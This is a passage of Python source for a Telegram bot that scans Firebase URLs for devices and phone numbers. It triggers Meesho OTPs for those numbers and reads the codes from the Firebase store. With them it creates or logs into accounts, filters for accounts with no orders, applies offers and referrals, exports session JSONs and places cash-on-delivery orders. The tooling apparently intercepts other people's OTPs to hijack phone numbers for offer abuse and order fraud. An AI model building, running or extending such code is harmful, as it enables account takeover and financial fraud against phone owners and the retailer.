            try: await on_progress(done[0], total, len(buckets["success"]),
                                   len(buckets["hold_30m_1h"]),
                                   len(buckets["failed"]) + len(failed1))
            except: pass

    async def worker(item):
        if should_cancel and should_cancel(): return
        async with job_sem:
            async with _COD_GLOBAL_SEM:
                if should_cancel and should_cancel(): return
                status, info = await loop.run_in_executor(_COD_EXECUTOR, cod_process_one,
                                                          item, product_id, addr_cfg)
        async with state_lock:
            if status in ("success","hold_fod_active"):
                if status == "success": buckets["success"].append(info)
                else: buckets["hold_30m_1h"].append(info); counts["hold_fod_active"] += 1
            else: failed1.append((item, status, info))
            done[0] += 1
            if done[0] % 3 == 0 or done[0] == total: await report()

    await asyncio.gather(*(worker(a) for a in accounts), return_exceptions=True)

    retry_q = []
    for item, status, info in failed1:
        if cod_retryable(status, info): retry_q.append((item, status, info))
        else:
            info["reason"] = status; buckets["failed"].append(info); counts[status] += 1

    for _ in range(COD_ACCOUNT_RETRIES):
        if not retry_q or (should_cancel and should_cancel()): break
        await asyncio.sleep(1.5); nxt = []
        for item, prev_st, prev_info in retry_q:
            if should_cancel and should_cancel():
                prev_info["reason"] = prev_st
                buckets["failed"].append(prev_info); counts[prev_st] += 1; continue
            async with job_sem:
                async with _COD_GLOBAL_SEM:
                    st, inf = await loop.run_in_executor(_COD_EXECUTOR, cod_process_one,
                                                          item, product_id, addr_cfg)
            if st in ("success","hold_fod_active"):
                if st == "success": buckets["success"].append(inf)
                else: buckets["hold_30m_1h"].append(inf); counts["hold_fod_active"] += 1
            else: nxt.append((item, st, inf))
        retry_q = nxt
        await report()

    for _, st, inf in retry_q:
        inf["reason"] = st; buckets["failed"].append(inf); counts[st] += 1

    return {"buckets":buckets, "counts":dict(counts), "total":total}

# ============================================================
# BOT GLOBALS
# ============================================================
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher(storage=MemoryStorage())
BOT_START_TIME = time.time()

class S(StatesGroup):
    FB_INPUT = State(); TXT_UPLOAD = State(); ADD_FB = State()
    SET_OFFER = State(); SET_REFER = State(); SEARCH_NUM = State()
    PROCESSING = State(); START_SCAN = State()
    JSON_FIXER = State()
    ADD_ADMIN = State(); REMOVE_ADMIN = State()
    FORCE_SUB_CHANNEL = State(); FORCE_FB_CHANNEL = State()

def is_admin(uid): return uid in admins_load()

async def _require_sub(uid, chat_id):
    cfg = force_sub_load()
    if not cfg.get("enabled") or not cfg.get("channel"): return True
    if is_admin(uid): return True
    try:
        m = await bot.get_chat_member(chat_id=cfg["channel"], user_id=uid)
        if m.status in ("member","administrator","creator"): return True
    except Exception as e: logger.warning(f"[force-sub] {e}")
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📢 Join Channel", url=f"https://t.me/{cfg['channel'].lstrip('@')}")],
        [InlineKeyboardButton(text="✅ I Joined", callback_data="check_sub")],
    ])
    await bot.send_message(chat_id, f"🔒 <b>Join Required</b>\n👉 <b>{cfg['channel']}</b>", reply_markup=kb)
    return False

async def _forward_firebase(urls, user_id, username=""):
    cfg = force_fb_load()
    if not cfg.get("enabled") or not cfg.get("channel"): return
    try:
        body = (f"📥 <b>New Firebase Submitted</b>\n"
                f"👤 <b>User:</b> <code>{user_id}</code>"
                + (f" (@{username})" if username else "") + "\n"
                f"🕒 {datetime.now().strftime('%d %b %Y %H:%M:%S')}\n"
                + "\n".join(f"{i+1}. <code>{u}</code>" for i, u in enumerate(urls[:15]))
                + (f"\n<i>… +{len(urls)-15} more</i>" if len(urls) > 15 else ""))
        await bot.send_message(cfg["channel"], body)
    except Exception as e: logger.warning(f"[force-fb] {e}")

class LiveState:
    def __init__(self):
        self.active_firebase = "—"; self.active_firebase_name = "—"
        self.current_phone = "—"; self.current_device = "—"
        self.queue_remaining = 0; self.total_in_batch = 0; self.batch_index = 0
        self.success = 0; self.failed = 0; self.timeout = 0
        self.skipped_with_orders = 0; self.last_otp = "—"; self.last_phone = "—"
        self.last_skipped_phone = "—"; self.last_skipped_date = "—"
        self.last_update_ts = time.time(); self.started_at = None; self.running = False
    def mark(self): self.last_update_ts = time.time()
    def speed_per_min(self):
        if not self.started_at: return 0.0
        return (self.success + self.failed) / (max(1.0, time.time() - self.started_at) / 60.0)

LIVE = LiveState()
STATE_JOBS: Dict[str, dict] = {}
FB_SCAN_QUEUE: List[str] = []
_queue_running = False
_queue_lock = asyncio.Lock()
STATUS_WATCHERS: Dict[int, int] = {}
_status_task: Optional[asyncio.Task] = None

# ============================================================
# UI HELPERS
# ============================================================
BAR = "━━━━━━━━━━━━━━━━━━━━━━━━"
DOT = "•"

def banner(title, emoji="✨"):
    return f"{emoji} <b>{title}</b> {emoji}\n<code>{BAR}</code>\n"

def footer_tip(txt): return f"\n<code>{BAR}</code>\n💡 <i>{txt}</i>"

def fmt_duration(sec):
    sec = int(sec); h, r = divmod(sec, 3600); m, s = divmod(r, 60)
    if h: return f"{h}h {m}m {s}s"
    if m: return f"{m}m {s}s"
    return f"{s}s"

def human_phone(p):
    if not p: return "—"
    return f"+91 {p[:5]} {p[5:]}" if len(p) == 10 else p

def _auto_style(text, cb):
    t = (text or "").lower(); c = (cb or "").lower()
    if any(k in t for k in ("cancel","remove","delete","close","stop","❌","⏹","🗑","clear")): return "danger"
    if any(k in t for k in ("download","zip","add","test","refresh","✅","📥","📦","➕","🔄","start","▶️","upload")): return "success"
    if c == "noop": return None
    return "primary"

def B(text, callback_data=None, style="auto", **kw):
    if style == "auto": style = _auto_style(text, callback_data)
    if callback_data is not None: kw["callback_data"] = callback_data
    if style: kw["style"] = style
    try: return InlineKeyboardButton(text=text, **kw)
    except Exception:
        kw.pop("style", None); return InlineKeyboardButton(text=text, **kw)

# ============================================================
# KEYBOARDS
# ============================================================
def kb_home(is_admin_user):
    rows = [
        [B("🎯 Meesho JSON Generator", callback_data="gen_home")],
        [B("🧩 JSON Fixer", callback_data="fixer_home")],
        [B("📊 Live Status", callback_data="status"), B("❓ Help", callback_data="help")],
        [B("🔄 Refresh", callback_data="home")],
    ]
    if is_admin_user: rows.append([B("👑 Admin Panel", callback_data="admin")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_gen_home():
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("🔐 Single Firebase", callback_data="go_single"),
         B("📄 Bulk TXT Upload", callback_data="go_txt")],
        [B("▶️ Start Scan", callback_data="start_scan_home"),
         B("⏹ Stop Scan", callback_data="cancel_proc")],
        [B("📱 Numbers", callback_data="nums:0"),
         B("📥 Download All", callback_data="dl_all")],
        [B("🔥 Firebase Manager", callback_data="fbm"),
         B("🔍 Search Number", callback_data="search")],
        [B("📊 Live Status", callback_data="status"),
         B("🏷 Set Offer", callback_data="set_offer")],
        [B("🔗 Set Refer Link", callback_data="set_refer"),
         B("❓ Help", callback_data="help")],
        [B("🔙 Main Menu", callback_data="home"),
         B("🔄 Refresh", callback_data="gen_home")],
    ])

def kb_fixer_home():
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("📤 Upload & Run COD", callback_data="fixer_upload")],
        [B("📜 View Last Job Results", callback_data="fixer_results"),
         B("❓ Fixer Help", callback_data="fixer_help")],
        [B("🔙 Main Menu", callback_data="home")],
    ])

def kb_back_home(back_cb="home"):
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("🔙 Back", callback_data=back_cb), B("🏠 Main Menu", callback_data="home")],
    ])

def kb_cancel():
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("⏹ Cancel", callback_data="cancel_proc"), B("🏠 Main Menu", callback_data="home")],
    ])

def kb_status():
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("🔄 Refresh", callback_data="status"), B("⏹ Close Live", callback_data="status_close")],
        [B("🔙 Back", callback_data="gen_home"), B("🏠 Main Menu", callback_data="home")],
    ])

def kb_numbers(page, total, search=None):
    per = 10; offset = page * per
    rows_db, _ = db_list(offset=offset, limit=per, search=search)
    rows = []
    for r in rows_db:
        tag = "🆕" if r["is_new"] else "🔁"
        fb = fb_short_name(r["firebase_source"] or "")
        rows.append([B(f"{tag} {human_phone(r['phone'])} · 🔥 {fb}",
                       callback_data=f"num:{r['id']}:{page}")])
    nav = []
    if page > 0: nav.append(B("⬅️ Prev", callback_data=f"nums:{page-1}"))
    nav.append(B(f"📄 {page+1}/{max(1,(total+per-1)//per)}", callback_data="noop"))
    if offset + per < total: nav.append(B("Next ➡️", callback_data=f"nums:{page+1}"))
    if nav: rows.append(nav)
    rows.append([B("🔍 Search", callback_data="search"), B("📦 ZIP All", callback_data="dl_all")])
    rows.append([B("🔙 Back", callback_data="gen_home"), B("🏠 Main Menu", callback_data="home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_num_detail(nid, page):
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("📥 Download .json", callback_data=f"dl:{nid}")],
        [B("🗑 Delete", callback_data=f"del:{nid}:{page}"),
         B("📱 All numbers", callback_data=f"nums:{page}")],
        [B("🔙 Back", callback_data=f"nums:{page}"), B("🏠 Main Menu", callback_data="home")],
    ])

def kb_fbm():
    data = fb_list_load(); rows = []; cr = []
    for i, item in enumerate(data[:50]):
        name = fb_short_name(item["url"])
        on = "🟢" if item.get("enabled", True) else "⚪️"
        cr.append(B(f"{on} {name}", callback_data=f"fb_manage_single:{i}"))
        if len(cr) == 5: rows.append(cr); cr = []
    if cr: rows.append(cr)
    rows.append([B("➕ Add Firebase", callback_data="fb_add")])
    if data: rows.append([B("🗑 Clear All", callback_data="fb_clear_all")])
    if any(i.get("enabled", True) for i in data):
        rows.append([B("▶️ Start Scan All Enabled", callback_data="fb_scan_all")])
    rows.append([B("🔙 Back", callback_data="gen_home"), B("🏠 Main Menu", callback_data="home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_fb_single_manage(idx):
    data = fb_list_load(); on_text = "Toggle"
    if 0 <= idx < len(data):
        item = data[idx]
        on_text = "⚪️ Disable" if item.get("enabled", True) else "🟢 Enable"
    return InlineKeyboardMarkup(inline_keyboard=[
        [B(on_text, callback_data=f"fb_toggle:{idx}"), B("🧪 Test", callback_data=f"fb_test:{idx}")],
        [B("🗑 Delete", callback_data=f"fb_del:{idx}")],
        [B("🔙 Back to Manager", callback_data="fbm"), B("🏠 Main Menu", callback_data="home")],
    ])

def kb_admin():
    return InlineKeyboardMarkup(inline_keyboard=[
        [B("📊 Stats", callback_data="a_stats"), B("👥 User JSON Stats", callback_data="a_userjson")],
        [B("👑 Manage Admins", callback_data="a_admins"), B("🔒 Force Sub", callback_data="a_forcesub")],
        [B("📢 Force FB Channel", callback_data="a_forcefb"), B("👥 All Users", callback_data="a_users")],
        [B("⚙️ COD Config", callback_data="a_codcfg"), B("🧹 Clear DB", callback_data="a_clear")],
        [B("🔄 Refresh", callback_data="admin"), B("🏠 Main Menu", callback_data="home")],
    ])

# ============================================================
# STATUS SCREEN
# ============================================================
def render_status_text():
    up = fmt_duration(time.time() - BOT_START_TIME)
    state = "🟢 RUNNING" if LIVE.running else "🟡 IDLE"
    return (
        f"📊 <b>LIVE STATUS</b> · {state}\n<code>{BAR}</code>\n"
        f"🤖 <b>Bot:</b> v{BOT_VERSION}\n🕒 <b>Uptime:</b> {up}\n"
        f"👑 <b>Admins:</b> {len(admins_load())} · 👥 <b>Users:</b> {len(USER_DB)}\n"
        f"<code>{BAR}</code>\n🔥 <b>Active Firebase:</b>\n   {DOT} <b>{LIVE.active_firebase_name}</b>\n"
        f"   <code>{(LIVE.active_firebase or '—')[:60]}</code>\n"
        f"📄 <b>Batch:</b> {LIVE.batch_index}/{LIVE.total_in_batch or '—'}\n"
        f"📋 <b>Queue:</b> {len(FB_SCAN_QUEUE)} pending\n<code>{BAR}</code>\n"
        f"📱 <b>Current:</b> <code>{human_phone(LIVE.current_phone)}</code>\n"
        f"📟 <b>Device:</b> {LIVE.current_device}\n"
        f"⏳ <b>Remaining:</b> {LIVE.queue_remaining}\n<code>{BAR}</code>\n"
        f"✅ Success: {LIVE.success} · ❌ Failed: {LIVE.failed} · ⏱ Timeout: {LIVE.timeout}\n"
        f"⚡ <b>Speed:</b> {LIVE.speed_per_min():.1f}/min\n<code>{BAR}</code>\n"
        f"🧾 Last OTP: <code>{LIVE.last_otp}</code> on <code>{human_phone(LIVE.last_phone)}</code>\n"
        f"💾 Stored JSONs: {db_count()}\n🏷 Offer: {offer_display()}\n🔗 Refer: {refer_display()}"
    )

async def _status_refresher():
    while True:
        try:
            await asyncio.sleep(2.0)
            if not STATUS_WATCHERS: continue
            text = render_status_text(); dead = []
            for cid, mid in list(STATUS_WATCHERS.items()):
                try:
                    await bot.edit_message_text(chat_id=cid, message_id=mid, text=text,
                                              parse_mode=ParseMode.HTML, reply_markup=kb_status())
                except Exception: dead.append(cid)
            for c in dead: STATUS_WATCHERS.pop(c, None)
        except asyncio.CancelledError: return
        except Exception as e: logger.error(f"status: {e}")

# ============================================================
# GENERATOR WORKER
# ============================================================
async def auto_create_meesho(phone, device_id, fb_url, is_cancelled_cb):
    try:
        fod_ctx = None; thr = offer_threshold()
        if thr:
            roll = await asyncio.to_thread(fod_roll_until, thr, refer_load())
            if not roll.get("ok"): return {"success": False, "error": roll.get("error")}
            fod_ctx = roll["fod"]
        trigger_ms = int(time.time() * 1000)
        otp_res = send_meesho_otp(phone)
        if not otp_res.get("ok"): return {"success": False, "error": f"OTP send: {otp_res.get('error','?')}"}
        if fod_ctx:
            otp_res["session"]["fod"] = fod_ctx
            otp_res["session"]["instance_id"] = fod_ctx["instance_id"]
        otp = await poll_meesho_otp(fb_url, device_id, trigger_ms, timeout=OTP_TIMEOUT_SECONDS,
                                    is_cancelled=is_cancelled_cb)
        if is_cancelled_cb and is_cancelled_cb(): return {"success": False, "error": "Cancelled"}
        if not otp: return {"success": False, "error": "OTP timeout"}
        res = verify_meesho_otp(phone, otp, otp_res["session"])
        if res.get("ok"):
            ps = str(res["phone"])
            account_json = {"mobile": ps, "user_id": res["user_id"],
                            "phone": ps if ps.startswith("+") else f"+91{ps}",
                            "xo": res["xo"],
                            "ox": base64.urlsafe_b64encode(secrets.token_bytes(64)).decode().rstrip("=")[:88] + "Q",
                            "instance_id": res["instance_id"], "gaid": res["ga_id"],
                            "identity": None}
            return {"success": True, "otp": otp, "account_json": account_json,
                    "user_id": res["user_id"], "is_new": res.get("is_new", True),
                    "instance_id": res["instance_id"], "app_session_id": res["app_session_id"],
                    "xo": res["xo"], "ga_id": res["ga_id"],
                    "fod_bucket": (fod_ctx or {}).get("bucket")}
        return {"success": False, "error": res.get("error","Verify failed"), "otp": otp}
    except asyncio.CancelledError: raise
    except Exception as e:
        logger.error(f"[{phone}] {e}")
        return {"success": False, "error": str(e)[:200]}

class SessionCtx:
    def __init__(self):
        self.cancelled = False; self.lock = asyncio.Lock()
        self.worker_tasks = []; self.device_queue = []; self.next_index = 0

_sessions: Dict[int, SessionCtx] = {}
def ctx(uid):
    if uid not in _sessions: _sessions[uid] = SessionCtx()
    return _sessions[uid]

async def _worker(ses, user_id, chat_id, fb_url):
    while True:
        if ses.cancelled: return
        async with ses.lock:
            if ses.next_index >= len(ses.device_queue): return
            idx = ses.next_index; ses.next_index += 1
            device_id, phones, name = ses.device_queue[idx]
        if not device_id or not phones:
            async with ses.lock:
                LIVE.queue_remaining = max(0, len(ses.device_queue) - ses.next_index)
                LIVE.mark()
            continue
        for phone in phones:
            if ses.cancelled: return
            if len(phone) != 10: continue
            if db_phone_exists(phone): continue
            while OFFER_WAITING["on"] and not ses.cancelled: await asyncio.sleep(1)
            if ses.cancelled: return
            LIVE.current_phone = phone; LIVE.current_device = name; LIVE.mark()
            res = await auto_create_meesho(phone, device_id, fb_url, lambda: ses.cancelled)
            if ses.cancelled: return
            if res.get("success"):
                order = check_order_history(res, phone)
                blob = res["account_json"]
                if not order.get("ok"):
                    async with ses.lock: LIVE.failed += 1; LIVE.mark()
                    try: db_insert(phone, fb_url, name, res.get("otp"), res.get("user_id"),
                                   res.get("is_new"), blob, user_id, status='check_failed')
                    except: pass
                    try:
                        await bot.send_message(chat_id,
                            f"⚠️ Order check failed — skipped\n📱 <code>{human_phone(phone)}</code>")
                    except: pass
                    break
                if not order["zero"]:
                    async with ses.lock:
                        LIVE.skipped_with_orders += 1; LIVE.last_skipped_phone = phone
                        LIVE.last_skipped_date = order.get("last_date") or "—"; LIVE.mark()
                    try: db_insert(phone, fb_url, name, res.get("otp"), res.get("user_id"),
                                   res.get("is_new"), blob, user_id, status='skipped_orders')
                    except: pass
                    break
                async with ses.lock:
                    LIVE.success += 1; LIVE.last_otp = res.get("otp","—")
                    LIVE.last_phone = phone
                    db_insert(phone, fb_url, name, res.get("otp"), res.get("user_id"),
                              res.get("is_new"), blob, user_id, status='saved')
                try:
                    fdata = json.dumps(blob, indent=2).encode()
                    await bot.send_document(chat_id,
                        document=BufferedInputFile(fdata, filename=f"meesho_{phone}.json"),
                        caption=(f"✅ <b>Account Created</b> {'🆕' if res.get('is_new') else '🔁'}\n"
                                 f"📱 <code>{human_phone(phone)}</code>\n"
                                 f"🔥 {fb_short_name(fb_url)}\n"
                                 f"🔐 OTP: <code>{res.get('otp','')}</code>\n"
                                 f"🆔 <code>{res.get('user_id')}</code>\n"
                                 f"🏷 Offer: {offer_display()}\n🔗 Refer: {refer_display()}"))
                except Exception as e: logger.error(f"send doc: {e}")
                if offer_load() and not OFFER_WAITING["on"]:
                    OFFER_WAITING["on"] = True
                    try:
                        st = dp.fsm.get_context(bot=bot, chat_id=chat_id, user_id=user_id)
                        await st.set_state(S.SET_OFFER)
                        await bot.send_message(chat_id,
                            f"🎯 Offer complete! Naya offer bhejo (ya <code>clear</code>).")
                    except: pass
                break
            else:
                async with ses.lock:
                    err = str(res.get("error","")).lower()
                    if "timeout" in err: LIVE.timeout += 1
                    LIVE.failed += 1
                LIVE.mark()
        async with ses.lock:
            LIVE.queue_remaining = max(0, len(ses.device_queue) - ses.next_index); LIVE.mark()

async def process_single_firebase(user_id, chat_id, fb_url, send_summary=True, progress_msg=None):
    ses = _sessions[user_id] = SessionCtx()
    LIVE.active_firebase = fb_url; LIVE.active_firebase_name = fb_short_name(fb_url)
    LIVE.current_phone = "—"; LIVE.current_device = "—"
    LIVE.running = True; LIVE.mark()
    owns_msg = progress_msg is None
    async def _edit(text, kb):
        nonlocal progress_msg
        if progress_msg is None:
            progress_msg = await bot.send_message(chat_id, text, reply_markup=kb); return
        try: await bot.edit_message_text(chat_id=chat_id, message_id=progress_msg.message_id,
                                        text=text, reply_markup=kb)
        except: pass
    await _edit(f"🔍 <b>Scanning Firebase...</b>\n🔥 <b>{fb_short_name(fb_url)}</b>", kb_cancel())
    try:
        devices = await fetch_online_devices(fb_url)
        if ses.cancelled:
            if owns_msg: await _edit("⏹ Cancelled.", kb_back_home("gen_home"))
            return {"ok": False, "reason": "cancelled"}
        if not devices:
            if owns_msg and send_summary:
                await _edit(f"⚠️ No online devices on <code>{fb_short_name(fb_url)}</code>",
                            kb_back_home("gen_home"))
            return {"ok": False, "reason": "no_devices"}
        valid = [(cid, info) for cid, info in devices.items() if info.get("phones")]
        if not valid:
            if owns_msg and send_summary:
                await _edit(f"⚠️ No valid phones on <code>{fb_short_name(fb_url)}</code>",
                            kb_back_home("gen_home"))
            return {"ok": False, "reason": "no_phone"}
        ses.device_queue = [(cid, info["phones"], info.get("name") or f"D_{cid[:6]}")
                            for cid, info in valid]
        LIVE.queue_remaining = len(ses.device_queue)
        total_nums = sum(len(d[1]) for d in ses.device_queue)
        await _edit(f"🚀 <b>Processing</b>\n🔥 {fb_short_name(fb_url)}\n"
                    f"📡 Devices: {len(ses.device_queue)} · Phones: {total_nums}", kb_cancel())
        n = min(MAX_WORKERS_PER_USER, len(ses.device_queue))
        ses.worker_tasks = [asyncio.create_task(_worker(ses, user_id, chat_id, fb_url)) for _ in range(n)]
        await asyncio.gather(*ses.worker_tasks, return_exceptions=True)
        if owns_msg:
            await _edit(f"✅ <b>Done</b> — {fb_short_name(fb_url)}\n"
                        f"✅ {LIVE.success} · ❌ {LIVE.failed} · ⏱ {LIVE.timeout}",
                        kb_back_home("gen_home"))
        return {"ok": True, "total": len(ses.device_queue)}
    finally:
        LIVE.running = False; LIVE.mark()

async def scan_complete_alert(chat_id):
    try:
        await bot.send_message(chat_id,
            f"🏁 <b>SCAN COMPLETE</b>\n✅ {LIVE.success}\n❌ {LIVE.failed}\n"
            f"⏱ {LIVE.timeout}\n⚠️ Orders skipped: {LIVE.skipped_with_orders}",
            reply_markup=kb_back_home("gen_home"))
    except Exception as e: logger.error(f"alert: {e}")

# ============================================================
# HOME / MENU HANDLERS
# ============================================================
async def send_home(chat_id, uid):
    text = (
        f"{banner('MEESHO MULTI-TOOL','🤖')}"
        f"v{BOT_VERSION}\n<code>{BAR}</code>\n"
        f"🎯 <b>Meesho JSON Generator</b> — Firebase scan → accounts\n"
        f"🧩 <b>JSON Fixer</b> — COD order place from account JSON\n"
        f"<code>{BAR}</code>\n"
        f"💾 Stored JSONs: <b>{db_count()}</b> · 🔥 Firebases: <b>{len(fb_list_load())}</b>\n"
        f"🕒 Uptime: <b>{fmt_duration(time.time()-BOT_START_TIME)}</b>\n"
        f"<code>{BAR}</code>\n👇 Neeche se tool chuno."
    )
    await bot.send_message(chat_id, text, reply_markup=kb_home(is_admin(uid)))

async def send_gen_home(chat_id, uid):
    text = (
        f"{banner('MEESHO JSON GENERATOR','🎯')}"
        f"💾 Stored: <b>{db_count()}</b> · 🔥 FBs: <b>{len(fb_list_load())}</b>\n"
        f"🏷 Offer: {offer_display()}\n🔗 Refer: {refer_display()}\n<code>{BAR}</code>\n"
        f"👇 Firebase scan, bulk upload, numbers, downloads — sab yahan."
    )
    await bot.send_message(chat_id, text, reply_markup=kb_gen_home())

async def send_fixer_home(chat_id, uid):
    cfg = cod_config_load(); pid = cfg.get("product_id"); addr = cfg.get("address") or {}
    pid_line = f"<code>{pid}</code>" if pid else "<i>not set — admin /setproduct</i>"
    text = (
        f"{banner('JSON FIXER / COD RUNNER','🧩')}"
        f"<b>Product ID:</b> {pid_line}\n"
        f"<b>Address:</b> {addr.get('name') or '—'} · {addr.get('city') or '—'} - <code>{addr.get('pin') or '—'}</code>\n"
        f"<code>{BAR}</code>\n"
        f"📤 Account JSON bhejo — bot COD order place karega (prepaid → FOD wait → COD)."
    )
    await bot.send_message(chat_id, text, reply_markup=kb_fixer_home())

@dp.message(CommandStart())
async def h_start(m, state):
    add_user(m.from_user.id); await state.clear()
    if not await _require_sub(m.from_user.id, m.chat.id): return
    await send_home(m.chat.id, m.from_user.id)

@dp.message(Command("menu","home"))
async def h_menu(m, state):
    add_user(m.from_user.id); await state.clear()
    if not await _require_sub(m.from_user.id, m.chat.id): return
    await send_home(m.chat.id, m.from_user.id)

@dp.callback_query(F.data == "home")
async def cb_home(c, state):
    await c.answer(); await state.clear()
    try: await c.message.delete()
    except: pass
    await send_home(c.message.chat.id, c.from_user.id)

@dp.callback_query(F.data == "gen_home")
async def cb_gen_home(c, state):
    await c.answer(); await state.clear()
    try: await c.message.delete()
    except: pass
    await send_gen_home(c.message.chat.id, c.from_user.id)

@dp.callback_query(F.data == "fixer_home")
async def cb_fixer_home(c, state):
    if not await _require_sub(c.from_user.id, c.message.chat.id): await c.answer(); return
    await c.answer(); await state.clear()
    try: await c.message.delete()
    except: pass
    await send_fixer_home(c.message.chat.id, c.from_user.id)

@dp.callback_query(F.data == "noop")
async def cb_noop(c): await c.answer()

@dp.callback_query(F.data == "check_sub")
async def cb_check_sub(c):
    await c.answer()
    cfg = force_sub_load()
    if not cfg.get("enabled"): await send_home(c.message.chat.id, c.from_user.id); return
    try:
        m = await bot.get_chat_member(chat_id=cfg["channel"], user_id=c.from_user.id)
        ok = m.status in ("member","administrator","creator")
    except: ok = False
    if ok:
        await c.message.edit_text("✅ Subscribed!")
        await send_home(c.message.chat.id, c.from_user.id)
    else: await c.answer("❌ Pehle join karo.", show_alert=True)

HELP_TXT = (f"{banner('HELP','❓')}"
            "🔐 <b>Single Firebase</b> — one URL scan\n"
            "📄 <b>Bulk TXT</b> — many URLs in one .txt\n"
            "📱 <b>Numbers</b> — extracted list\n"
            "🔥 <b>Firebase Manager</b> — save/enable/test\n"
            "🧩 <b>JSON Fixer</b> — COD order from account JSON\n"
            "📊 <b>Live Status</b> — realtime dashboard\n\n"
            "⌨️ /start /menu /status /numbers /firebase /help /admin")

@dp.message(Command("help"))
async def h_help(m): await m.answer(HELP_TXT, reply_markup=kb_back_home("gen_home"))

@dp.callback_query(F.data == "help")
async def cb_help(c):
    await c.answer(); await c.message.edit_text(HELP_TXT, reply_markup=kb_back_home("gen_home"))

@dp.message(Command("status"))
async def h_status(m):
    msg = await m.answer(render_status_text(), reply_markup=kb_status())
    STATUS_WATCHERS[m.chat.id] = msg.message_id

@dp.callback_query(F.data == "status")
async def cb_status(c):
    await c.answer("Refreshed")
    try:
        await c.message.edit_text(render_status_text(), reply_markup=kb_status())
        STATUS_WATCHERS[c.message.chat.id] = c.message.message_id
    except: pass

@dp.callback_query(F.data == "status_close")
async def cb_status_close(c):
    await c.answer("Live off"); STATUS_WATCHERS.pop(c.message.chat.id, None)
    try: await c.message.edit_text(render_status_text() + "\n\n⏹ <i>Live closed.</i>",
                                    reply_markup=kb_back_home("gen_home"))
    except: pass

# ============================================================
# NUMBERS / SEARCH / DOWNLOADS
# ============================================================
@dp.message(Command("numbers"))
async def h_numbers(m): await show_numbers(m.chat.id, 0)

async def show_numbers(chat_id, page, edit_msg=None, search=None):
    rows, total = db_list(offset=page*10, limit=10, search=search)
    if total == 0:
        text = f"{banner('NUMBERS','📱')}❌ Koi number extract nahi hua.\n{footer_tip('Pehle Single Firebase chalao.')}"
    else:
        text = (f"{banner('NUMBERS','📱')}📊 Total: <b>{total}</b> · Page <b>{page+1}</b>\n"
                + (f"🔎 Filter: <code>{search}</code>\n" if search else "")
                + f"<code>{BAR}</code>\n👇 Click any number for details.")
    kb = kb_numbers(page, total, search=search)
    if edit_msg:
        try: await edit_msg.edit_text(text, reply_markup=kb); return
        except: pass
    await bot.send_message(chat_id, text, reply_markup=kb)

@dp.callback_query(F.data.startswith("nums:"))
async def cb_nums(c):
    await c.answer(); page = int(c.data.split(":",1)[1])
    await show_numbers(c.message.chat.id, page, edit_msg=c.message)

@dp.callback_query(F.data.startswith("num:"))
async def cb_num_detail(c):
    await c.answer(); _, sid, spage = c.data.split(":")
    nid, page = int(sid), int(spage); r = db_get(nid)
    if not r:
        await c.message.edit_text("❌ Not found.", reply_markup=kb_back_home("gen_home")); return
    created = datetime.fromtimestamp(r["created_at"]).strftime("%d %b %Y, %H:%M")
    prev = r["json_blob"]
    if len(prev) > 600: prev = prev[:600] + "..."
    text = (f"{banner('DETAIL','📱')}📞 <code>{human_phone(r['phone'])}</code>\n"
            f"🔥 {fb_short_name(r['firebase_source'] or '')}\n"
            f"📟 {r['device_name'] or '—'}\n🔐 OTP: <code>{r['otp'] or '—'}</code>\n"
            f"🆔 <code>{r['user_id'] or '—'}</code>\n🕒 {created}\n<code>{BAR}</code>\n"
            f"<pre>{prev}</pre>")
    await c.message.edit_text(text, reply_markup=kb_num_detail(nid, page))

@dp.callback_query(F.data.startswith("dl:"))
async def cb_dl(c):
    await c.answer("Preparing..."); nid = int(c.data.split(":",1)[1]); r = db_get(nid)
    if not r:
        await bot.send_message(c.message.chat.id, "❌ Not found.", reply_markup=kb_back_home("gen_home")); return
    await bot.send_document(c.message.chat.id,
        document=BufferedInputFile(r["json_blob"].encode("utf-8"), filename=f"meesho_{r['phone']}.json"),
        caption=f"📥 <code>{human_phone(r['phone'])}</code>")

@dp.callback_query(F.data.startswith("del:"))
async def cb_del(c):
    _, sid, spage = c.data.split(":"); db_delete(int(sid)); await c.answer("Deleted")
    await show_numbers(c.message.chat.id, int(spage), edit_msg=c.message)

@dp.callback_query(F.data == "dl_all")
async def cb_dl_all(c):
    await c.answer()
    await c.message.edit_text(f"{banner('DOWNLOAD','📥')}Kaun se accounts?",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("🆕 New only", callback_data="dl_filter:new")],
            [B("🔁 Old only", callback_data="dl_filter:old")],
            [B("📦 All", callback_data="dl_filter:all")],
            [B("🔙 Back", callback_data="gen_home"), B("🏠 Main Menu", callback_data="home")],
        ]))

@dp.callback_query(F.data.startswith("dl_filter:"))
async def cb_dl_filter(c):
    await c.answer("Building ZIP..."); ft = c.data.split(":",1)[1]
    if ft == "new": rows = db_all_blobs(True); label = "New"
    elif ft == "old": rows = db_all_blobs(False); label = "Old"
    else: rows = db_all_blobs(); label = "All"
    if not rows:
        await c.message.edit_text(f"❌ No {label.lower()} accounts.", reply_markup=kb_back_home("gen_home")); return
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        used = {}
        for r in rows:
            phone = r["phone"]; n = used.get(phone, 0); used[phone] = n+1
            name = f"meesho_{phone}.json" if n == 0 else f"meesho_{phone}_{n}.json"
            zf.writestr(name, r["json_blob"])
    buf.seek(0)
    await bot.send_document(c.message.chat.id,
        document=BufferedInputFile(buf.getvalue(), filename=f"meesho_{label.lower()}_{int(time.time())}.zip"),
        caption=f"📦 {len(rows)} {label} accounts", reply_markup=kb_back_home("gen_home"))

@dp.callback_query(F.data == "search")
async def cb_search(c, state):
    await c.answer(); await state.set_state(S.SEARCH_NUM)
    await c.message.edit_text(f"{banner('SEARCH','🔍')}Number type karo:",
                              reply_markup=kb_back_home("gen_home"))

@dp.message(S.SEARCH_NUM)
async def h_search(m, state):
    q = re.sub(r"\D","", m.text or ""); await state.clear()
